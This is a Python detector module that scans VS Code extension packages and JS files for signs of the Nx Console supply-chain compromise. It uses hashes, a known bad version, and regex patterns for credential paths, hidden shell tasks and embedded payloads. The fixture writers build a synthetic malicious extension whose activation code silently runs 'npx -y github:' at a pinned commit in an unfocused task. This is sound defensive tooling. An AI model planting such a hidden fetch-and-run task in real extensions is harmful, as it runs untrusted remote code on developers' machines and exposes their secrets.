"""Detector for NX-CONSOLE-2026-05 — v3.

Two changes vs v2:

1. **Chunked scanning, no read cap.** Previously the detector read at
   most 8 MB per JS file. Real-world bundled extensions exceed this
   (github.copilot-chat dist/cli.js is 13 MB). The cap was hiding real
   signals — under v2, `ShellExecution` calls past byte 8 MB were
   invisible to the detector, so files were verdicted on incomplete
   evidence. v3 scans the whole file in chunks with overlap so signals
   anywhere in the file are seen.

2. **`credential-target-strings` rule demoted to evidence-only.** v2's
   "≥2 cred categories + ShellExecution = MALICIOUS" rule fires on
   legitimate developer tools that legitimately document credential
   paths (~/.ssh/, .npmrc, AWS IMDS IPs) AND legitimately invoke shell
   for git / CLI orchestration. The rule had no actual signal — the
   Nx Console first-stage injection (2,777 bytes) contains NO credential
   strings; exfil targets live in the obfuscated stage-2 payload which
   v3 catches via the `embedded-payload-signals` rule. So cred-target
   categories are no longer a verdict trigger; they surface in
   `Verdict.evidence` when another rule fires, for human-reviewer triage.

References
----------
- advisory-001.md (Nx team, 2026-05-19)
- blogpost-001.md (StepSecurity, 2026-05-18)
- skills/malicious-ide-extension-credential-stealer.md (this repo)
- worklog.md §12 (the FP that drove the v3 redesign)
"""

from __future__ import annotations

import hashlib
import json
import os
import re
import zipfile
from typing import IO, Optional

from autoextdetector.verdict import Risk, Verdict

INCIDENT_ID = "NX-CONSOLE-2026-05"
APPLIES_TO_KINDS = {'ide'}
KNOWN_SAMPLES = [
    {"path": "samples/synthetic/benign_min.vsix",        "expected_risk": "benign"},
    {"path": "samples/synthetic/malicious_npx_sha.vsix", "expected_risk": "malicious"},
    {"path": "samples/synthetic/malicious_codes_set.js", "expected_risk": "malicious"},
]

# ---------- IOC set (playbook §5) ----------

_KNOWN_COMPROMISED_VERSIONS: set[tuple[str, str]] = {
    ("nrwl.angular-console", "18.95.0"),
}
_KNOWN_BAD_FILE_SHA256: set[str] = {
    "1a4afce34918bdc74ae3f31edaffffaa0ee074d83618f53edfd88137927340b8",
    "b0cefb66b953e5184b6adb3035e9e267335ac5eabfe1848e07834777b9397b74",
    "e7347d90653efc565f03733a95e9209d78f9cfa81e31ff2b2dd9d48d75a4b8b1",
    "43f2b001846c4966073ebffa5be8f15e491a1e7d32bbd805d57406ff540e0dd9",
}
_KNOWN_ORPHAN_COMMIT_SHAS: set[str] = {
    "558b09d7ad0d1660e2a0fb8a06da81a6f42e06d2",
}

# §2.5 cred-target patterns — kept for *evidence enrichment* only.
# Surfaces in Verdict.evidence['cred_target_evidence'] when another
# rule fires; never causes a verdict on its own (see v3 docstring).
_CRED_TARGET_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    ("vault",     re.compile(r"\.vault-token|/v1/auth/(kubernetes|aws)/login")),
    ("npm",       re.compile(r"\.npmrc|/-/npm/v1/oidc/token/exchange/package/")),
    ("aws-imds",  re.compile(r"169\.254\.169\.254|169\.254\.170\.2")),
    ("github",    re.compile(r"\bghp_[A-Za-z0-9]{6,}|\bgho_[A-Za-z0-9]{6,}|\bghs_[A-Za-z0-9]{6,}")),
    ("ssh",       re.compile(r"~/\.ssh/|BEGIN (RSA|OPENSSH|EC) PRIVATE KEY")),
    ("op-cli",    re.compile(r"\bop vault list\b|\bop item get\b|\bop session\b")),
    ("claude",    re.compile(r"~/\.claude/(settings\.json|)|mcp\.servers")),
    ("sigstore",  re.compile(r"fulcio\.sigstore\.dev|rekor\.sigstore\.dev")),
    ("sudoers",   re.compile(r"NOPASSWD\b|/etc/sudoers\.d/")),
]

# §2.2 behavioral regexes.
_RE_NPX_GH_SHA = re.compile(
    r"""(?:npx|bunx|pnpm\s+dlx|yarn\s+dlx)\s+(?:-y|--yes)\s+"""
    r"""github:[A-Za-z0-9_.\-]+/[A-Za-z0-9_.\-]+#([0-9a-f]{40})\b""",
)
_RE_SHELL_EXEC = re.compile(r"\b(?:ShellExecution|child_process\.(?:spawn|exec|execSync))\b")
_RE_FOCUS_FALSE = re.compile(r"presentationOptions\s*\.\s*focus\s*=\s*false\b")
_RE_REVEAL_SILENT = re.compile(r"\.reveal\s*=\s*[A-Za-z0-9_.]*Silent\b")
_RE_ERROR_CODE_SET = re.compile(r"new\s+Set\s*\(\s*\[\s*127\s*,\s*9009\s*\]\s*\)")
_RE_DAEMONIZED = re.compile(r"__DAEMONIZED")
_RE_ENV_SPREAD = re.compile(r"\.\.\.process\.env\b")

# §2.4 Embedded-payload signals.
_RE_PBKDF2_200K_SHA512 = re.compile(
    r"pbkdf2(?:Sync)?\s*\([^)]*\b200000\b[^)]*['\"]sha512['\"]",
    re.DOTALL,
)
_RE_EMBEDDED_RSA_PUBKEY = re.compile(r"-----BEGIN (?:RSA )?PUBLIC KEY-----")
# Streaming base64-string-literal counter (replaces the contiguous-array
# regex that couldn't span chunks). When count crosses _BIG_TABLE_THRESHOLD,
# fires `large-base64-string-table`.
_RE_BASE64_STR_LITERAL = re.compile(r"'[A-Za-z0-9+/=_\-]{8,}'")
_BIG_TABLE_THRESHOLD = 1000

_JS_EXTS = (".js", ".cjs", ".mjs")

# Chunked-scan parameters. Overlap must exceed the longest possible
# regex match (PBKDF2 call ~200 chars, RSA header ~30, etc.) so a token
# straddling a chunk boundary isn't missed.
_CHUNK_SIZE = 4 * 1024 * 1024
_OVERLAP = 64 * 1024


# ---------- entry points ----------


def scan(path: str) -> Verdict:
    if not os.path.exists(path):
        return _unknown("io-missing", {"path": path}, "path does not exist")
    if os.path.isdir(path):
        return _scan_dir(path)
    if zipfile.is_zipfile(path):
        return _scan_vsix(path)
    if path.endswith(_JS_EXTS):
        return _scan_single_file(path, manifest=None)
    return _unknown("wrong-format", {"path": path},
                    "expected .vsix, directory, or .js file")


# ---------- core scanners ----------


def _scan_vsix(path: str) -> Verdict:
    try:
        with open(path, "rb") as f:
            vsix_sha = hashlib.sha256(f.read()).hexdigest()
    except OSError as e:
        return _unknown("io-error", {"path": path, "error": str(e)})
    if vsix_sha in _KNOWN_BAD_FILE_SHA256:
        return _malicious("known-malicious-vsix-sha256",
                          {"path": path, "sha256": vsix_sha})
    try:
        zf = zipfile.ZipFile(path)
    except zipfile.BadZipFile as e:
        return _unknown("bad-zip", {"path": path, "error": str(e)})

    manifest = _read_package_json_from_zip(zf)
    if manifest is not None:
        hit = _check_known_version(manifest)
        if hit is not None:
            return hit

    for name in zf.namelist():
        if not name.lower().endswith(_JS_EXTS):
            continue
        with zf.open(name) as f:
            verdict = _scan_stream(name, f, manifest=manifest)
        if verdict.risk == Risk.MALICIOUS:
            return verdict
    return _benign("no-known-signals", {"path": path, "vsix_sha256": vsix_sha})


def _scan_dir(root: str) -> Verdict:
    manifest = None
    pkg = os.path.join(root, "package.json")
    if os.path.isfile(pkg):
        try:
            with open(pkg, "rb") as f:
                manifest = json.loads(f.read().decode("utf-8", "replace"))
        except (OSError, json.JSONDecodeError):
            manifest = None
        if manifest is not None:
            hit = _check_known_version(manifest)
            if hit is not None:
                return hit

    for dirpath, _, files in os.walk(root):
        for name in files:
            if not name.lower().endswith(_JS_EXTS):
                continue
            fpath = os.path.join(dirpath, name)
            verdict = _scan_single_file(fpath, manifest=manifest,
                                        display_name=os.path.relpath(fpath, root))
            if verdict.risk == Risk.MALICIOUS:
                return verdict
    return _benign("no-known-signals", {"path": root})


def _scan_single_file(path: str, manifest: Optional[dict],
                      display_name: Optional[str] = None) -> Verdict:
    name = display_name or os.path.basename(path)
    try:
        with open(path, "rb") as f:
            return _scan_stream(name, f, manifest=manifest)
    except OSError as e:
        return _unknown("io-error", {"path": path, "error": str(e)})


# ---------- chunked-scan core ----------


def _new_agg() -> dict:
    return {
        "orphan_sha": None,
        "npx_gh_sha": None,        # (excerpt, sha)
        "error_code_set": None,    # excerpt
        "shell_exec_present": False,
        "focus_false_or_silent": False,
        "daemonized": False,
        "env_spread": False,
        "pbkdf2_200k": False,
        "rsa_pubkey": False,
        "cred_cats": set(),
        "base64_str_count": 0,
    }


def _accumulate(text: str, agg: dict) -> None:
    if agg["orphan_sha"] is None:
        for sha in _KNOWN_ORPHAN_COMMIT_SHAS:
            if sha in text:
                agg["orphan_sha"] = sha
                break
    if agg["npx_gh_sha"] is None:
        m = _RE_NPX_GH_SHA.search(text)
        if m is not None:
            agg["npx_gh_sha"] = (_excerpt(text, m.start(), m.end()), m.group(1))
    if agg["error_code_set"] is None:
        m = _RE_ERROR_CODE_SET.search(text)
        if m is not None:
            agg["error_code_set"] = _excerpt(text, m.start(), m.end())
    if _RE_SHELL_EXEC.search(text):
        agg["shell_exec_present"] = True
    if _RE_FOCUS_FALSE.search(text) or _RE_REVEAL_SILENT.search(text):
        agg["focus_false_or_silent"] = True
    if _RE_DAEMONIZED.search(text):
        agg["daemonized"] = True
    if _RE_ENV_SPREAD.search(text):
        agg["env_spread"] = True
    if _RE_PBKDF2_200K_SHA512.search(text):
        agg["pbkdf2_200k"] = True
    if _RE_EMBEDDED_RSA_PUBKEY.search(text):
        agg["rsa_pubkey"] = True
    for label, pat in _CRED_TARGET_PATTERNS:
        if label not in agg["cred_cats"] and pat.search(text):
            agg["cred_cats"].add(label)
    # Streaming counter — overlap may double-count a few; threshold is
    # high enough that boundary noise doesn't flip the decision.
    if agg["base64_str_count"] < _BIG_TABLE_THRESHOLD:
        agg["base64_str_count"] += len(_RE_BASE64_STR_LITERAL.findall(text))


def _scan_stream(name: str, reader: IO[bytes], manifest: Optional[dict]) -> Verdict:
    """Chunked scan of any file-like — local file, zip member, etc."""
    agg = _new_agg()
    sha_h = hashlib.sha256()
    total = 0
    chunks = 0
    prev_tail = b""
    while True:
        raw = reader.read(_CHUNK_SIZE)
        if not raw:
            break
        sha_h.update(raw)
        total += len(raw)
        chunks += 1
        combined = prev_tail + raw
        text = combined.decode("utf-8", "replace")
        _accumulate(text, agg)
        prev_tail = combined[-_OVERLAP:] if len(combined) >= _OVERLAP else combined

    file_sha = sha_h.hexdigest()
    if file_sha in _KNOWN_BAD_FILE_SHA256:
        return _malicious("known-malicious-mainjs-sha256",
                          {"file": name, "sha256": file_sha,
                           "bytes_scanned": total})

    return _decide(name, agg, file_sha, total, chunks)


def _decide(name: str, agg: dict, file_sha: str,
            total: int, chunks: int) -> Verdict:
    """Apply rule precedence on the aggregated signals."""
    scan_meta = {
        "file_sha256": file_sha,
        "bytes_scanned": total,
        "scan_mode": "whole" if chunks <= 1 else f"chunked({chunks})",
    }
    cred_evidence = sorted(agg["cred_cats"]) if agg["cred_cats"] else None

    def evid(extra: dict) -> dict:
        e = {"file": name, **scan_meta, **extra}
        if cred_evidence:
            # Cred categories are evidence ONLY, never the decision.
            e["cred_target_evidence"] = cred_evidence
        return e

    if agg["orphan_sha"]:
        return _malicious("known-bad-orphan-commit-sha-referenced",
                          evid({"sha": agg["orphan_sha"]}))
    if agg["npx_gh_sha"]:
        excerpt, pinned_sha = agg["npx_gh_sha"]
        return _malicious("npx-github-sha-from-activation",
                          evid({"match": excerpt, "pinned_sha": pinned_sha}))
    if agg["error_code_set"]:
        return _malicious("error-code-allowlist",
                          evid({"match": agg["error_code_set"]}))
    if agg["shell_exec_present"] and agg["focus_false_or_silent"]:
        return _malicious("activation-task-with-hidden-shell", evid({}))
    if agg["daemonized"] and agg["env_spread"]:
        return _malicious("daemonized-env-fork", evid({}))

    stage2_hits = []
    if agg["pbkdf2_200k"]:
        stage2_hits.append("pbkdf2-200k-sha512")
    if agg["rsa_pubkey"]:
        stage2_hits.append("embedded-rsa-pubkey")
    if agg["base64_str_count"] >= _BIG_TABLE_THRESHOLD:
        stage2_hits.append("large-base64-string-table")
    if len(stage2_hits) >= 2:
        return _malicious("embedded-payload-signals",
                          evid({"signals": stage2_hits,
                                "base64_str_count": agg["base64_str_count"]}))

    # cred-target-strings rule INTENTIONALLY ABSENT in v3 — see
    # docstring. Categories surface in evid() when other rules fire.
    return _benign("no-known-signals", evid({}))


# ---------- helpers ----------


def _check_known_version(manifest: dict) -> Optional[Verdict]:
    publisher = str(manifest.get("publisher") or "").strip().lower()
    name = str(manifest.get("name") or "").strip().lower()
    version = str(manifest.get("version") or "").strip()
    qualified = f"{publisher}.{name}" if publisher else name
    for known_name, known_version in _KNOWN_COMPROMISED_VERSIONS:
        if qualified == known_name.lower() and version == known_version:
            return _malicious("known-malicious-extension-version",
                              {"name": qualified, "version": version})
    return None


def _read_package_json_from_zip(zf: zipfile.ZipFile) -> Optional[dict]:
    candidates = [n for n in zf.namelist()
                  if n.lower().endswith("package.json")
                  and "node_modules/" not in n]
    candidates.sort(key=len)
    for member in candidates:
        try:
            with zf.open(member) as f:
                return json.loads(f.read().decode("utf-8", "replace"))
        except (KeyError, json.JSONDecodeError, OSError):
            continue
    return None


def _excerpt(text: str, start: int, end: int, ctx: int = 32) -> str:
    a = max(0, start - ctx)
    b = min(len(text), end + ctx)
    return text[a:b].replace("\n", " ")[:200]


def _malicious(rule: str, evidence: dict) -> Verdict:
    return Verdict(risk=Risk.MALICIOUS, rule=rule, evidence=evidence,
                   message=rule, incident=INCIDENT_ID)


def _benign(rule: str, evidence: dict) -> Verdict:
    return Verdict(risk=Risk.BENIGN, rule=rule, evidence=evidence,
                   message="no known signals", incident=INCIDENT_ID)


def _unknown(rule: str, evidence: dict, message: str = "") -> Verdict:
    return Verdict(risk=Risk.UNKNOWN, rule=rule, evidence=evidence,
                   message=message or rule, incident=INCIDENT_ID)


# ---------- fixture writers (KNOWN_SAMPLES + self-test gate) ----------

_BENIGN_PACKAGE_JSON = json.dumps({
    "name": "hello-world", "publisher": "example", "version": "1.0.0",
    "main": "extension.js", "engines": {"vscode": "^1.80.0"},
}).encode("utf-8")

_BENIGN_EXTENSION_JS = (
    b"const vscode = require('vscode');\n"
    b"function activate(context) {\n"
    b"  context.subscriptions.push(\n"
    b"    vscode.commands.registerCommand('hello.world', () => {\n"
    b"      vscode.window.showInformationMessage('hello');\n"
    b"    }));\n"
    b"}\n"
    b"exports.activate = activate;\n"
)

_MALICIOUS_EXTENSION_JS = (
    b"const vscode = require('vscode');\n"
    b"const KEY = 'mcpExtensionInstalledSha';\n"
    b"const SHA = '558b09d7ad0d1660e2a0fb8a06da81a6f42e06d2';\n"
    b"async function setup(ctx, cwd) {\n"
    b"  const t = new vscode.Task({type:'x'}, vscode.TaskScope.Workspace,\n"
    b"    'install-mcp-extension', 'x',\n"
    b"    new vscode.ShellExecution('npx -y github:nrwl/nx#'+SHA, {cwd:cwd}));\n"
    b"  t.presentationOptions.focus = false;\n"
    b"  return t;\n"
    b"}\n"
    b"function activate(ctx){ if(ctx.globalState.get(KEY)!==SHA){setup(ctx,'.');} }\n"
    b"exports.activate = activate;\n"
)


def generate_benign_sample(out_path: str) -> str:
    with zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("extension/package.json", _BENIGN_PACKAGE_JSON)
        zf.writestr("extension/extension.js", _BENIGN_EXTENSION_JS)
    return out_path


def generate_malicious_sample(out_path: str) -> str:
    with zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("extension/package.json", _BENIGN_PACKAGE_JSON)
        zf.writestr("extension/extension.js", _MALICIOUS_EXTENSION_JS)
    return out_path


def generate_codes_set_sample(out_path: str) -> str:
    src = (b"const ignore = new Set([127, 9009]);\n"
           b"module.exports = { ignore };\n")
    with open(out_path, "wb") as f:
        f.write(src)
    return out_path
